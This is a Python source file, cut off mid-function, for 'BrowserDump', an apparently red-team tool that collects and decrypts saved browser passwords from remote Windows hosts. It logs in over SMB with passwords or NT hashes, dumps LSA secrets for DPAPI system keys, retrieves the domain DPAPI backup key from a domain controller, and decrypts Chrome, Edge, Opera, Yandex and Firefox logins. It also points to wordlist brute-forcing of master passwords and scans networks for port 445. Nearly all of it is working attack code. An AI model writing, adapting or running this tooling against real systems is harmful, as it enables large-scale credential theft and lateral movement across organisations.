#!/usr/bin/env python3
"""
BrowserDump — Unified CLI for offline browser credential extraction.

Subcommands:
  collect   Download browser blobs from a host via SMB
  keys      Extract/convert DPAPI master keys
  extract   Decrypt passwords from a specific browser
  firefox   Decrypt Firefox passwords (NSS, not DPAPI)
  batch     Decrypt all Chromium browsers at once
  history   Display or classify browser history
  run       Full pipeline: collect + keys + extract + report
"""
from __future__ import annotations

import argparse
import datetime
import json
import os
import sys
from pathlib import Path

# Suppress impacket Registry.__del__ traceback on interpreter shutdown
_orig_unraisablehook = getattr(sys, "unraisablehook", None)
def _quiet_unraisablehook(unraisable):
    if "Registry.__del__" in str(unraisable.object):
        return
    if _orig_unraisablehook:
        _orig_unraisablehook(unraisable)
sys.unraisablehook = _quiet_unraisablehook

# Ensure project root and modules dir are importable
_PROJECT_ROOT = str(Path(__file__).resolve().parent.parent)
_MODULES_DIR = str(Path(_PROJECT_ROOT) / "modules")
sys.path.insert(0, _PROJECT_ROOT)
sys.path.insert(0, _MODULES_DIR)


# ---------------------------------------------------------------------------
# ANSI helpers
# ---------------------------------------------------------------------------

def _supports_color():
    return hasattr(sys.stdout, "isatty") and sys.stdout.isatty()

_COLOR = _supports_color()

def _c(code, text):
    return "\033[%sm%s\033[0m" % (code, text) if _COLOR else text

def _bold(t):   return _c("1", t)
def _dim(t):    return _c("2", t)
def _green(t):  return _c("92", t)
def _red(t):    return _c("91", t)
def _yellow(t): return _c("93", t)
def _cyan(t):   return _c("96", t)
def _mag(t):    return _c("95", t)
def _white(t):  return _c("97", t)

import re as _re
_ANSI_RE = _re.compile(r"\033\[[0-9;]*m")

def _visible_len(s):
    """Return visible length of string (without ANSI codes)."""
    return len(_ANSI_RE.sub("", s))

def _pad(s, width):
    """Left-align string s to width, accounting for ANSI codes."""
    vl = _visible_len(s)
    return s + " " * max(0, width - vl)


# ---------------------------------------------------------------------------
# UI primitives for the modern output
# ---------------------------------------------------------------------------

def _banner_global(targets, username, domain=""):
    """Print once at the start of the run."""
    auth = username
    if domain:
        auth = "%s@%s" % (username, domain)
    ts = datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%d %H:%M UTC")
    scope_str = targets[0] if len(targets) == 1 else "%d hosts" % len(targets)
    w = 58
    print()
    print(_dim(" " + "═" * w))
    print(_bold("  BrowserDump v1.0.0") + _dim("  │  ") + ts)
    print(_dim("  Scope: ") + _cyan(scope_str) + _dim("  │  Auth: ") + _white(auth))
    print(_dim(" " + "═" * w))


def _host_header(target, idx, total):
    """Print per-host separator."""
    print()
    print(_bold(" ┌─ %s " % target) + _dim("(%d/%d) " % (idx, total)) + _dim("─" * max(0, 45 - len(target))))


def _step(title):
    print(_bold("\n [*] %s " % title) + _dim("─" * max(0, 52 - len(title))))


def _ok(msg):
    print("   " + _green("✓") + " " + msg)


def _fail(msg):
    print("   " + _red("✗") + " " + msg)


def _info(msg):
    print("   " + _dim("·") + " " + msg)


def _warn(msg):
    print("   " + _yellow("!") + " " + msg)


# ---------------------------------------------------------------------------
# Scan blobs directory and produce summary table
# ---------------------------------------------------------------------------

_BROWSER_COLS = ("yandex", "chrome", "edge", "opera", "firefox")

def _scan_blobs_summary(blobs_dir: Path) -> dict:
    """Scan blobs_dir and return {user: {browser: status}} where status is '✓', '✓²⁰', '✗ reason', or None."""
    summary = {}
    if not blobs_dir.is_dir():
        return summary
    for user_dir in sorted(blobs_dir.iterdir()):
        if not user_dir.is_dir() or user_dir.name in ("systemkeys",):
            continue
        row = {}
        for browser in ("yandex", "chrome", "edge", "opera"):
            bdir = user_dir / browser
            ls = bdir / "Local State"
            ld = bdir / "Login Data"
            ya = bdir / "Ya Passman Data"
            if not ls.is_file():
                row[browser] = None
                continue
            # Check for v20
            has_v20 = False
            try:
                import base64
                with open(ls, encoding="utf-8") as f:
                    data = json.load(f)
                if data.get("os_crypt", {}).get("app_bound_encrypted_key"):
                    has_v20 = True
            except Exception:
                pass
            data_file = ya if browser == "yandex" else ld
            if data_file.is_file():
                row[browser] = "✓²⁰" if has_v20 else "✓"
            else:
                row[browser] = "✗"
        # Firefox
        moz_dir = user_dir / "mozila_firefox"
        if moz_dir.is_dir():
            has_ff = False
            for pd in moz_dir.iterdir():
                if pd.is_dir() and (pd / "key4.db").is_file():
                    has_ff = True
                    break
            row["firefox"] = "✓" if has_ff else None
        else:
            row["firefox"] = None
        summary[user_dir.name] = row

    # CNG
    cng_dir = blobs_dir / "systemkeys"
    if cng_dir.is_dir():
        cng_count = len([f for f in cng_dir.iterdir() if f.is_file()])
        summary["__cng__"] = cng_count
    return summary


def _print_collect_table(summary: dict, blobs_dir: Path):
    """Print the compact user/browser matrix."""
    cng_count = summary.get("__cng__", 0)
    if not summary or (len(summary) == 1 and "__cng__" in summary):
        _warn("No browser data found")
        return

    total_files = sum(
        1 for k, row in summary.items() if k != "__cng__"
        for v in row.values() if isinstance(v, str) and v.startswith("✓")
    )
    errors = sum(
        1 for k, row in summary.items() if k != "__cng__"
        for v in row.values() if isinstance(v, str) and v.startswith("✗")
    )

    user_count = sum(1 for k in summary if k != "__cng__")
    print("   Users: %s  │  Files: %s  │  Errors: %s" % (
        _bold(str(user_count)),
        _bold(str(total_files)),
        (_red(str(errors)) if errors else _dim("0")),
    ))
    print()

    # Header
    name_w = max((len(u) for u in summary if u != "__cng__"), default=10) + 1
    name_w = max(name_w, 22)
    col_w = 8
    hdr = "   %-*s" % (name_w, "User")
    for col in _BROWSER_COLS:
        hdr += "%-*s" % (col_w, col.capitalize()[:col_w])
    print(_dim(hdr))
    print(_dim("   " + "─" * name_w + ("─" * col_w) * len(_BROWSER_COLS)))

    col_w = 8
    for user in sorted(u for u in summary if u != "__cng__"):
        row = summary[user]
        line = "   %-*s" % (name_w, user)
        for col in _BROWSER_COLS:
            val = row.get(col)
            if val is None:
                cell = _dim("·")
            elif val.startswith("✓"):
                cell = _green(val)
            else:
                cell = _red("✗")
            line += _pad(cell, col_w)
        print(line)

    if cng_count:
        print()
        _info("CNG SystemKeys: %d files" % cng_count)

    # v20 summary
    v20_users = {}
    for user, row in summary.items():
        if user == "__cng__":
            continue
        for br, val in row.items():
            if val and "²⁰" in val:
                v20_users.setdefault(br, []).append(user)
    if v20_users:
        parts = []
        for br in ("chrome", "edge"):
            if br in v20_users:
                parts.append("%s (%s)" % (br.capitalize(), ", ".join(v20_users[br])))
        if parts:
            _info("v20 detected: %s" % "; ".join(parts))


# ---------------------------------------------------------------------------
# Decrypt step with per-browser result lines
# ---------------------------------------------------------------------------

def _decrypt_all(blobs_dir: Path, mk_file: Path, target: str, verbose: bool,
                  system_mk_file: Path | None = None,
                  locked_info: dict | None = None) -> tuple[list[dict], dict]:
    """Decrypt all browsers and print per-browser status lines.

    Returns (results, attention) where attention = {"locked": [...], "key_mismatch": [...]}.
    """
    all_results = []
    attention = {"locked": [], "key_mismatch": []}
    cng_dir = blobs_dir / "systemkeys"
    cng_path = str(cng_dir) if cng_dir.is_dir() else None
    sys_mk = str(system_mk_file) if system_mk_file and system_mk_file.exists() else None

    for user_dir in sorted(blobs_dir.iterdir()):
        if not user_dir.is_dir() or user_dir.name == "systemkeys":
            continue
        user_name = user_dir.name

        # Chromium browsers
        for browser in ("chrome", "edge", "opera"):
            browser_dir = user_dir / browser
            if not (browser_dir / "Local State").is_file():
                continue
            data_file = browser_dir / "Login Data"
            if not data_file.is_file():
                _fail("%s/%s — Login Data missing" % (user_name, browser))
                continue
            try:
                # Suppress stderr from dpapick3/dploot failures
                import io, contextlib
                stderr_capture = io.StringIO()
                with contextlib.redirect_stderr(stderr_capture):
                    if browser == "chrome":
                        from chrome.chrome_extract import extract
                        results = extract(
                            blobs_dir=str(user_dir), masterkeys_path=str(mk_file),
                            system_mk_path=sys_mk, cng_key_path=cng_path,
                            verbose=False, host=target,
                        )
                    elif browser == "edge":
                        from edge.edge_extract import extract
                        results = extract(
                            blobs_dir=str(user_dir), masterkeys_path=str(mk_file),
                            system_mk_path=sys_mk,
                            verbose=False, host=target,
                        )
                    elif browser == "opera":
                        from opera.opera_extract import extract
                        results = extract(
                            blobs_dir=str(user_dir), masterkeys_path=str(mk_file),
                            verbose=False, host=target,
                        )
                    else:
                        continue
                pw_count = sum(1 for r in results if r.get("password"))
                all_results.extend(results)
                _ok("%-28s %s" % (
                    "%s/%s" % (user_name, browser),
                    _green("%d passwords" % pw_count) if pw_count else _dim("0 passwords"),
                ))
            except SystemExit:
                _fail("%-28s %s" % ("%s/%s" % (user_name, browser), _dim("key mismatch")))
                attention["key_mismatch"].append({"host": target, "user": user_name, "browser": browser})
            except Exception as e:
                err_msg = str(e).split("\n")[0][:60] if str(e) else "error"
                _fail("%-28s %s" % ("%s/%s" % (user_name, browser), _dim(err_msg)))

        # Yandex
        ya_dir = user_dir / "yandex"
        ya_db = ya_dir / "Ya Passman Data"
        ya_ls = ya_dir / "Local State"
        user_lock = (locked_info or {}).get(user_name, {})
        if ya_db.is_file() and ya_ls.is_file():
            if user_lock.get("yandex_locked"):
                _warn("%-28s %s" % ("%s/yandex" % user_name, _yellow("🔒 master password → yandex-brute")))
                attention["locked"].append({
                    "host": target, "user": user_name, "browser": "yandex",
                    "cmd": 'browserdump yandex-brute -d "%s" --wordlist <WORDLIST>' % str(ya_db),
                })
            else:
                try:
                    from lib.dpapi import parse_masterkeys_file, mk_lines_to_dict, extract_dpapi_blob, dpapi_decrypt, HAS_DPAPICK3
                    from yandex.yandex_extract import extract as yandex_extract

                    mk_lines = parse_masterkeys_file(mk_file)
                    key_a = None
                    if HAS_DPAPICK3:
                        mk_dict = mk_lines_to_dict(mk_lines)
                        blob = extract_dpapi_blob(str(ya_ls))
                        dec = dpapi_decrypt(blob, mk_dict)
                        if dec and len(dec) >= 32:
                            key_a = dec[:32]

                    if key_a:
                        results = yandex_extract(
                            db_path=str(ya_db), key_a_hex=key_a.hex(),
                            host=target, user=user_name, verbose=False,
                        )
                        pw_count = sum(1 for r in results if r.get("password"))
                        all_results.extend(results)
                        _ok("%-28s %s" % (
                            "%s/yandex" % user_name,
                            _green("%d passwords" % pw_count) if pw_count else _dim("0 passwords"),
                        ))
                    else:
                        _fail("%-28s %s" % ("%s/yandex" % user_name, _dim("key A not derived")))
                        attention["key_mismatch"].append({"host": target, "user": user_name, "browser": "yandex"})
                except (SystemExit, Exception) as e:
                    err_msg = str(e).split("\n")[0][:60] if str(e) else "error"
                    _fail("%-28s %s" % ("%s/yandex" % user_name, _dim(err_msg)))

        # Firefox
        moz_dir = user_dir / "mozila_firefox"
        if moz_dir.is_dir():
            if user_lock.get("firefox_locked"):
                _warn("%-28s %s" % ("%s/firefox" % user_name, _yellow("🔒 Primary Password → firefox-brute")))
                # Find profile dir for the command
                ff_profile = ""
                for pd in sorted(moz_dir.iterdir()):
                    if pd.is_dir() and (pd / "key4.db").is_file():
                        ff_profile = str(pd)
                        break
                attention["locked"].append({
                    "host": target, "user": user_name, "browser": "firefox",
                    "cmd": 'browserdump firefox-brute -d "%s" --wordlist <WORDLIST>' % ff_profile if ff_profile else "browserdump firefox-brute",
                })
            else:
                for profile_dir in sorted(moz_dir.iterdir()):
                    if not profile_dir.is_dir() or not (profile_dir / "key4.db").is_file():
                        continue
                    if not (profile_dir / "logins.json").is_file():
                        _info("%-28s %s" % ("%s/firefox" % user_name, _dim("no logins.json")))
                        continue
                    try:
                        import io, contextlib
                        stderr_capture = io.StringIO()
                        with contextlib.redirect_stderr(stderr_capture):
                            from firefox.firefox_extract import extract as ff_extract
                            results = ff_extract(profile_dir=str(profile_dir))
                        pw_count = sum(1 for r in results if r.get("password"))
                        for r in results:
                            r["host"] = target
                            r["user"] = user_name
                        all_results.extend(results)
                        _ok("%-28s %s" % (
                            "%s/firefox" % user_name,
                            _green("%d passwords" % pw_count) if pw_count else _dim("0 passwords"),
                        ))
                    except SystemExit:
                        _fail("%-28s %s" % ("%s/firefox" % user_name, _dim("decrypt failed")))
                    except Exception as e:
                        err_msg = str(e).split("\n")[0][:60] if str(e) else "error"
                        _fail("%-28s %s" % ("%s/firefox" % user_name, _dim(err_msg)))

    return all_results, attention


# ---------------------------------------------------------------------------
# Final summary card
# ---------------------------------------------------------------------------

def _print_summary(results: list[dict], session_dir: Path, output_path: str | None, targets: list[str]):
    from lib.analysis import analyze_credentials
    analysis = analyze_credentials(results)

    total = analysis["total"]
    decrypted = analysis["decrypted"]
    pct = int(decrypted / total * 100) if total else 0

    reuse = sum(e.get("count", 0) for e in analysis.get("reused_passwords", []))
    weak = len(analysis.get("weak_passwords", []))
    admin = len(analysis.get("admin_panels", []))
    internal = len(analysis.get("internal_resources", []))
    lateral = len(analysis.get("lateral_movement", []))

    browsers = set(r.get("browser", "?") for r in results)
    users = set(r.get("user", "?") for r in results)

    w = 52
    print()
    print(_dim("   ┌" + "─" * w + "┐"))
    print("   │  Total: %-6s │  Decrypted: %s (%s%%)%s│" % (
        _bold(str(total)),
        _bold(str(decrypted)),
        _green(str(pct)) if pct > 80 else _yellow(str(pct)),
        " " * max(1, w - 38 - len(str(total)) - len(str(decrypted)) - len(str(pct))),
    ))
    print("   │  Browsers: %-4s │  Users: %-5s%s│" % (
        _bold(str(len(browsers))),
        _bold(str(len(users))),
        " " * max(1, w - 32 - len(str(len(browsers))) - len(str(len(users)))),
    ))
    print(_dim("   ├" + "─" * w + "┤"))

    findings = []
    if reuse:
        findings.append(("⚠", "Password reuse:", str(reuse), "CRITICAL", "91"))
    if weak:
        findings.append(("⚠", "Weak passwords:", str(weak), "HIGH", "93"))
    if admin:
        findings.append(("⚠", "Admin panels:", str(admin), "CRITICAL", "91"))
    if internal:
        findings.append(("ℹ", "Internal resources:", str(internal), "", "96"))
    if lateral:
        findings.append(("→", "Lateral movement:", str(lateral), "HIGH", "93"))

    if findings:
        for icon, label, count, severity, color in findings:
            sev_str = "(%s)" % severity if severity else ""
            line = "   │  %s %-20s %s %s" % (icon, label, _c(color, count), _c(color, sev_str))
            # Pad to width
            visible_len = len("   │  %s %-20s %s %s" % (icon, label, count, sev_str))
            pad = w + 4 - visible_len
            if pad < 1:
                pad = 1
            print(line + " " * pad + "│")
    else:
        print("   │  " + _dim("No notable findings") + " " * (w - 21) + "│")

    print(_dim("   └" + "─" * w + "┘"))

    # File paths
    print()
    _info("Output:      %s" % _bold(str(session_dir) + "/"))
    if output_path:
        _info("  Report:    %s" % output_path)
    _info("  Creds:     %s" % str(session_dir / "credentials.json"))
    _info("  Session:   %s" % str(session_dir / "session.json"))

    return analysis


# ---------------------------------------------------------------------------
# Quick browser check: enumerate browser files WITHOUT downloading
# ---------------------------------------------------------------------------

_SKIP_USERS = {"All Users", "Default", "Default User", "Public", "desktop.ini"}
_BROWSER_PATHS = {
    "yandex": (
        r"AppData\Local\Yandex\YandexBrowser\User Data\Local State",
        r"AppData\Local\Yandex\YandexBrowser\User Data\Default\Ya Passman Data",
    ),
    "chrome": (
        r"AppData\Local\Google\Chrome\User Data\Local State",
        r"AppData\Local\Google\Chrome\User Data\Default\Login Data",
    ),
    "edge": (
        r"AppData\Local\Microsoft\Edge\User Data\Local State",
        r"AppData\Local\Microsoft\Edge\User Data\Default\Login Data",
    ),
    "opera": (
        r"AppData\Roaming\Opera Software\Opera Stable\Local State",
        r"AppData\Roaming\Opera Software\Opera Stable\Login Data",
    ),
}
_FF_PROFILE_BASE = r"AppData\Roaming\Mozilla\Firefox\Profiles"


def _smb_file_exists(conn, share, path):
    """Check if a file exists on SMB share (handles SHARING_VIOLATION as exists)."""
    try:
        conn.getFile(share, path, lambda x: None)
        return True
    except Exception as e:
        err = str(e)
        if "STATUS_SHARING_VIOLATION" in err or "STATUS_ACCESS_DENIED" in err:
            return True
        return False


def _quick_browser_check(host, username, password, domain, hashes):
    """Connect to host via SMB and check if any user has browser credential files.

    Returns dict: {username: {browser: (has_localstate, has_credfile), ...}} or None on error.
    Only includes users that have at least one browser with credential data.
    """
    try:
        from impacket.smbconnection import SMBConnection

        lmhash = ""
        nthash_val = ""
        if hashes:
            parts = hashes.split(":")
            lmhash = parts[0]
            nthash_val = parts[1] if len(parts) > 1 else ""

        conn = SMBConnection(host, host, None, timeout=10)
        conn.login(username, password, domain, lmhash, nthash_val)

        # List users
        try:
            user_entries = conn.listPath("C$", r"Users\*")
        except Exception:
            conn.close()
            return None

        users = []
        for e in user_entries:
            name = e.get_longname()
            if name in (".", "..") or name in _SKIP_USERS or not e.is_directory():
                continue
            users.append(name)

        result = {}
        for user in users:
            user_browsers = {}

            # Chromium browsers
            for browser, (ls_rel, cred_rel) in _BROWSER_PATHS.items():
                ls_path = r"Users\%s\%s" % (user, ls_rel)
                cred_path = r"Users\%s\%s" % (user, cred_rel)
                has_ls = _smb_file_exists(conn, "C$", ls_path)
                has_cred = _smb_file_exists(conn, "C$", cred_path) if has_ls else False
                if has_ls:
                    user_browsers[browser] = (has_ls, has_cred)

            # Firefox
            ff_base = r"Users\%s\%s" % (user, _FF_PROFILE_BASE)
            try:
                ff_entries = conn.listPath("C$", ff_base + r"\*")
                for e in ff_entries:
                    if e.get_longname() in (".", "..") or not e.is_directory():
                        continue
                    profile_path = ff_base + "\\" + e.get_longname()
                    has_key4 = _smb_file_exists(conn, "C$", profile_path + r"\key4.db")
                    if has_key4:
                        user_browsers["firefox"] = (True, True)
                        break
            except Exception:
                pass

            if user_browsers:
                result[user] = user_browsers

        conn.close()
        return result

    except Exception:
        return None


def _check_downloaded_creds(blobs_dir: Path) -> dict[str, dict]:
    """Check downloaded blobs for actual password entries and master password status.

    Returns {username: {"count": N, "yandex_locked": bool, "firefox_locked": bool}}
    for users that have non-empty credential stores OR locked browsers.
    """
    import sqlite3

    result = {}
    if not blobs_dir.is_dir():
        return result

    for user_dir in sorted(blobs_dir.iterdir()):
        if not user_dir.is_dir() or user_dir.name in ("systemkeys",):
            continue
        user_total = 0
        yandex_locked = False
        firefox_locked = False

        # Check Chromium Login Data (Chrome, Edge, Opera)
        for browser in ("chrome", "edge", "opera"):
            ld = user_dir / browser / "Login Data"
            if ld.is_file():
                try:
                    conn = sqlite3.connect(str(ld))
                    count = conn.execute(
                        "SELECT count(*) FROM logins "
                        "WHERE password_value IS NOT NULL AND length(password_value) > 0"
                    ).fetchone()[0]
                    conn.close()
                    user_total += count
                except Exception:
                    pass

        # Check Yandex Ya Passman Data + sealed_key (master password)
        ya = user_dir / "yandex" / "Ya Passman Data"
        if ya.is_file():
            try:
                conn = sqlite3.connect(str(ya))
                count = conn.execute("SELECT count(*) FROM logins").fetchone()[0]
                user_total += count
                # Check for master password
                try:
                    row = conn.execute("SELECT sealed_key FROM active_keys LIMIT 1").fetchone()
                    if row and row[0]:
                        import json as _json
                        sealed = _json.loads(row[0])
                        if sealed:
                            yandex_locked = True
                except (sqlite3.OperationalError, Exception):
                    pass
                conn.close()
            except Exception:
                pass

        # Check Firefox logins.json + Primary Password
        moz_dir = user_dir / "mozila_firefox"
        if moz_dir.is_dir():
            for profile in moz_dir.iterdir():
                lj = profile / "logins.json"
                k4 = profile / "key4.db"
                if lj.is_file():
                    try:
                        import json as _json
                        data = _json.loads(lj.read_text(encoding="utf-8"))
                        count = len(data.get("logins", []))
                        user_total += count
                    except Exception:
                        pass
                # Check Primary Password on key4.db
                if k4.is_file() and (lj.is_file()):
                    try:
                        conn = sqlite3.connect(str(k4))
                        row = conn.execute(
                            "SELECT item1, item2 FROM metadata WHERE id = 'password'"
                        ).fetchone()
                        conn.close()
                        if row:
                            # Try empty password verification
                            from pyasn1.codec.der import decoder
                            from hashlib import sha1, sha384, pbkdf2_hmac
                            from Cryptodome.Cipher import DES3, AES

                            global_salt = row[0]
                            item2 = row[1]
                            tup = decoder.decode(item2)
                            algo = str(tup[0][0][0])

                            if algo == "1.2.840.113549.1.12.5.1.3":  # 3DES
                                entry_salt = tup[0][0][0][1][0].asOctets()
                                cipher_t = tup[0][0][1].asOctets()
                                hp = sha1(global_salt + b"").digest()
                                import hmac as _hm
                                pes = entry_salt + b"\x00" * (20 - len(entry_salt))
                                chp = sha1(hp + entry_salt).digest()
                                k1 = _hm.new(chp, pes + entry_salt, sha1).digest()
                                tk = _hm.new(chp, pes, sha1).digest()
                                k2 = _hm.new(chp, tk + entry_salt, sha1).digest()
                                k = k1 + k2
                                clear = DES3.new(k[:24], DES3.MODE_CBC, k[-8:]).decrypt(cipher_t)
                            elif algo == "1.2.840.113549.1.5.13":  # AES
                                inner = tup[0][0][1]
                                entry_salt = inner[0][1][0].asOctets()
                                iteration_count = int(inner[0][1][1])
                                key_length = int(inner[0][1][2])
                                iv = b"\x04\x0e" + inner[1][1].asOctets()
                                cipher_t = tup[0][1].asOctets()
                                if len(global_salt) == 48:
                                    k = sha384(global_salt + b"").digest()
                                else:
                                    k = sha1(global_salt + b"").digest()
                                key = pbkdf2_hmac("sha256", k, entry_salt, iteration_count, dklen=key_length)
                                clear = AES.new(key, AES.MODE_CBC, iv).decrypt(cipher_t)
                            else:
                                clear = None

                            if clear != b"password-check\x02\x02":
                                firefox_locked = True
                    except Exception:
                        pass

        if user_total > 0 or yandex_locked or firefox_locked:
            result[user_dir.name] = {
                "count": user_total,
                "yandex_locked": yandex_locked,
                "firefox_locked": firefox_locked,
            }

    return result


# ---------------------------------------------------------------------------
# Pre-scan: filter hosts with open port 445
# ---------------------------------------------------------------------------

def _prescan_socket(targets: list[str], timeout: float = 2.0) -> list[str]:
    """Scan port 445 on each target using socket connect. Returns list of alive hosts."""
    import socket
    from concurrent.futures import ThreadPoolExecutor, as_completed

    alive = []

    def _check(ip):
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                s.settimeout(timeout)
                s.connect((ip, 445))
                return ip
        except (socket.timeout, ConnectionRefusedError, OSError):
            return None

    with ThreadPoolExecutor(max_workers=50) as pool:
        futures = {pool.submit(_check, ip): ip for ip in targets}
        for f in as_completed(futures):
            result = f.result()
            if result:
                alive.append(result)

    # Preserve original order
    alive_set = set(alive)
    return [t for t in targets if t in alive_set]


def _prescan_nmap(targets: list[str]) -> list[str]:
    """Scan port 445 using nmap. Returns list of alive hosts."""
    import subprocess, tempfile
    with tempfile.NamedTemporaryFile(mode="w", suffix=".txt", delete=False) as f:
        for t in targets:
            f.write(t + "\n")
        targets_file = f.name
    try:
        r = subprocess.run(
            ["nmap", "-p445", "--open", "-n", "-T4", "-iL", targets_file, "-oG", "-"],
            capture_output=True, text=True, timeout=300,
        )
        alive = []
        for line in r.stdout.splitlines():
            if "445/open" in line:
                parts = line.split()
                if len(parts) >= 2:
                    alive.append(parts[1])
        return alive
    except (subprocess.TimeoutExpired, FileNotFoundError):
        return targets
    finally:
        Path(targets_file).unlink(missing_ok=True)


def _prescan_masscan(targets: list[str], interface: str = None) -> list[str]:
    """Scan port 445 using masscan. Returns list of alive hosts."""
    import subprocess
    # Build target list as comma-separated
    cmd = ["sudo", "masscan", "-p445", "--rate", "1000"]
    if interface:
        cmd += ["--interface", interface]
    cmd += [",".join(targets)]
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=300)
        alive = []
        for line in r.stdout.splitlines():
            if "445/tcp" in line:
                parts = line.strip().split()
                if len(parts) >= 4:
                    alive.append(parts[-1])
        return alive if alive else targets
    except (subprocess.TimeoutExpired, FileNotFoundError):
        return targets


# ---------------------------------------------------------------------------
# cmd_run — full pipeline with modern output
# ---------------------------------------------------------------------------

def _get_dpapi_system(host: str, username: str, password: str, domain: str,
                       hashes: str) -> str | None:
    """Extract DPAPI_SYSTEM (MachineKey+UserKey) from a host via remote registry.

    Uses impacket RemoteOperations to save SECURITY hive remotely,
    then LSASecrets to extract DPAPI_SYSTEM.

    Returns '0x<machinekey><userkey>' hex string, or None on failure.
    """
    import warnings, gc
    warnings.filterwarnings("ignore", category=ResourceWarning)

    try:
        from impacket.smbconnection import SMBConnection
        from impacket.examples.secretsdump import RemoteOperations, LSASecrets

        lmhash = ""
        nthash_val = ""
        if hashes:
            parts = hashes.split(":")
            lmhash = parts[0]
            nthash_val = parts[1] if len(parts) > 1 else ""

        conn = SMBConnection(host, host, None, timeout=15)
        conn.login(username, password, domain, lmhash, nthash_val)

        remote_ops = RemoteOperations(conn, False)
        remote_ops.enableRegistry()
        boot_key = remote_ops.getBootKey()
        security_file = remote_ops.saveSECURITY()

        dpapi = {}

        def cb(st, s):
            if "dpapi_machinekey" in str(s):
                for line in str(s).split("\n"):
                    if line.startswith("dpapi_machinekey:"):
                        dpapi["mk"] = line.split(":")[1].strip()
                    elif line.startswith("dpapi_userkey:"):
                        dpapi["uk"] = line.split(":")[1].strip()

        lsa = LSASecrets(security_file, boot_key, remote_ops,
                         isRemote=True, history=False, perSecretCallback=cb)
        lsa.dumpSecrets()

        try:
            remote_ops.finish()
            conn.close()
        except Exception:
            pass
        # Force GC now while we can suppress the __del__ traceback
        import io as _io
        _old_stderr = sys.stderr
        sys.stderr = _io.StringIO()
        gc.collect()
        sys.stderr = _old_stderr

        mk = dpapi.get("mk", "").replace("0x", "")
        uk = dpapi.get("uk", "").replace("0x", "")
        if mk and uk:
            return "0x" + mk + uk
        return None

    except Exception:
        return None


def _fetch_backup_key(dc_host: str, username: str, password: str, domain: str,
                       hashes: str, output_dir: Path) -> Path | None:
    """Fetch domain DPAPI backup key from DC via LSARPC (same method as impacket-dpapi backupkeys).

    Connects to \\pipe\\lsarpc, retrieves G$BCKUPKEY_PREFERRED GUID,
    then fetches the actual private key and saves as .pvk file.
    """
    pvk_path = output_dir / "backupkey.pvk"
    if pvk_path.exists() and pvk_path.stat().st_size > 100:
        return pvk_path

    output_dir.mkdir(parents=True, exist_ok=True)

    try:
        import struct
        from impacket.dcerpc.v5 import transport, lsad
        from impacket.smbconnection import SMBConnection
        from impacket.uuid import bin_to_string
        from impacket.dpapi import PREFERRED_BACKUP_KEY, PVK_FILE_HDR
        from impacket import crypto

        # Parse hashes
        lmhash = ""
        nthash_val = ""
        if hashes:
            parts = hashes.split(":")
            lmhash = parts[0]
            nthash_val = parts[1] if len(parts) > 1 else ""

        # LSARPC connection via named pipe
        rpctransport = transport.DCERPCTransportFactory(r"ncacn_np:%s[\pipe\lsarpc]" % dc_host)
        rpctransport.set_credentials(username, password, domain, lmhash, nthash_val)
        rpctransport.set_connect_timeout(30)
        dce = rpctransport.get_dce_rpc()
        dce.connect()
        dce.bind(lsad.MSRPC_UUID_LSAD)

        # Get session key from the transport's SMB connection
        smb_conn = rpctransport.get_smb_connection()
        session_key = smb_conn.getSessionKey()

        resp = lsad.hLsarOpenPolicy2(dce, lsad.POLICY_GET_PRIVATE_INFORMATION)
        policy_handle = resp["PolicyHandle"]

        # Try both PREFERRED and P key names (same as impacket-dpapi)
        for keyname in ("G$BCKUPKEY_PREFERRED", "G$BCKUPKEY_P"):
            try:
                raw_secret = lsad.hLsarRetrievePrivateData(dce, policy_handle, keyname)
                buffer = crypto.decryptSecret(session_key, raw_secret)
                guid = bin_to_string(buffer)
                name = "G$BCKUPKEY_%s" % guid

                raw_key_secret = lsad.hLsarRetrievePrivateData(dce, policy_handle, name)
                secret = crypto.decryptSecret(session_key, raw_key_secret)

                key_version = struct.unpack("<L", secret[:4])[0]

                if key_version == 2:
                    backup_key = PREFERRED_BACKUP_KEY(secret)
                    pvk_blob = backup_key["Data"][:backup_key["KeyLength"]]

                    header = PVK_FILE_HDR()
                    header["dwMagic"] = 0xb0b5f11e
                    header["dwVersion"] = 0
                    header["dwKeySpec"] = 1
                    header["dwEncryptType"] = 0
                    header["cbEncryptData"] = 0
                    header["cbPvk"] = backup_key["KeyLength"]

                    pvk_path.write_bytes(header.getData() + pvk_blob)
                    dce.disconnect()
                    return pvk_path

                elif key_version == 1:
                    # Legacy key — not PVK format, skip to next
                    continue

            except Exception as inner_e:
                _info(_dim("key %s: %s" % (keyname, inner_e)))
                continue

        dce.disconnect()
        return None

    except Exception as e:
        _fail("backup key error: %s" % e)
        return None


def _download_raw_masterkeys(target: str, username: str, password: str,
                              domain: str, hashes: str, output_dir: Path) -> Path | None:
    """Download raw DPAPI master key files via SMB using mk_download.py. Returns export dir or None."""
    import subprocess
    mk_raw_dir = output_dir / "raw_masterkeys"
    if mk_raw_dir.is_dir() and any(mk_raw_dir.rglob("*")):
        return mk_raw_dir

    cmd = [
        sys.executable, str(Path(_MODULES_DIR) / "masterkeys" / "mk_download.py"),
        target, "-o", str(mk_raw_dir),
    ]
    if username:
        cmd += ["-u", username]
    if password:
        cmd += ["-p", password]
    if domain:
        cmd += ["-d", domain]
    if hashes:
        cmd += ["--hashes", hashes]

    try:
        r = subprocess.run(cmd, timeout=30, stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, text=True)
        if mk_raw_dir.is_dir() and any(mk_raw_dir.rglob("*")):
            return mk_raw_dir
        return None
    except (subprocess.TimeoutExpired, Exception):
        return None


def _convert_masterkeys(export_dir: Path, mk_output: Path,
                         password: str = None, pvk_path: Path = None,
                         nthash: str = None, user_filter: str = None) -> int:
    """Convert raw master key files to {GUID}:hex format using mk_convert.py. Returns key count."""
    import subprocess
    cmd = [
        sys.executable, str(Path(_MODULES_DIR) / "masterkeys" / "mk_convert.py"),
        "-e", str(export_dir),
        "-o", str(mk_output),
    ]
    if pvk_path:
        cmd += ["--pvk", str(pvk_path)]
    elif password:
        cmd += ["-p", password]
    elif nthash:
        cmd += ["--nthash", nthash]
    else:
        return 0

    # When using password (not pvk), only decrypt keys for the specific user
    # to avoid 60s+ crypto operations on all 66 files
    if user_filter and not pvk_path:
        cmd += ["--user", user_filter]

    timeout_val = 120 if pvk_path else 30

    try:
        r = subprocess.run(cmd, timeout=timeout_val, stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, text=True)
        if mk_output.exists() and mk_output.stat().st_size > 10:
